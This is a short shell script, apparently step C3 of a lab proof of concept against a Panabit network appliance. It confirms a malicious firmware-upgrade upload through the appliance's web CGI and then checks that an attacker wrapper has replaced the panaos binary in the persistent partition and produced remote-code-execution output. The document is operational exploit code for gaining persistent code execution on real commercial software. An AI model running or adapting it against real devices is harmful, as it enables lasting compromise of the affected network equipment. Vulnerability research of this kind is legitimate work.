# B08-25 PoC C3 - lab command executed inside the emulated Panabit guest after C2 (upload accepted).
# The browser's "confirm" button posts action=upgrade_sys_yes (sys_upgrade_center.html); the vendor
# monitor then copies the uploaded tree over /usr/panabit and /usr/ramdisk and restarts the engine.
. /etc/PG.conf
CURL=/usr/bin/curl
B=https://192.168.0.200
echo "=== C3 confirm: POST /cgi-bin/system/ajax_sys_upload?action=upgrade_sys_yes&method=sys ==="
date '+%T'
${CURL} -k -s -m 120 -b /tmp/cj -X POST "$B/cgi-bin/system/ajax_sys_upload?action=upgrade_sys_yes&method=sys" -D /tmp/poc_confirm.h; echo
grep -i -E '^(HTTP|Content-Type)' /tmp/poc_confirm.h
sleep 30
date '+%T'
echo "[success flag touched by ipe_monitor upgrade_system (ipe_monitor:226)]"; ls -la /usr/ramdisk/tmp/sys_up_success 2>&1
echo "[files in the persistent application partition /usr/panabit]"; ls -la /usr/panabit/bin/panaos /usr/panabit/bin/panaos.real /usr/panabit/urlencode /usr/panabit/poc_upload_inf_rce_persistent.txt 2>&1
echo "[/usr/panabit/bin/panaos is now]"; head -4 /usr/panabit/bin/panaos
echo "[wrapper executed by ipectrl start inside upgrade_system]"; cat /tmp/poc_panaos_wrapper_rce.txt 2>&1
echo "[processes]"; ps -eo pid,ppid,user,args | grep -E '[p]anaos|[i]pe_monitor|[i]pe_httpd'
echo "[engine]"; /usr/ramdisk/bin/floweye config stat 2>&1 | grep '^cfgload='
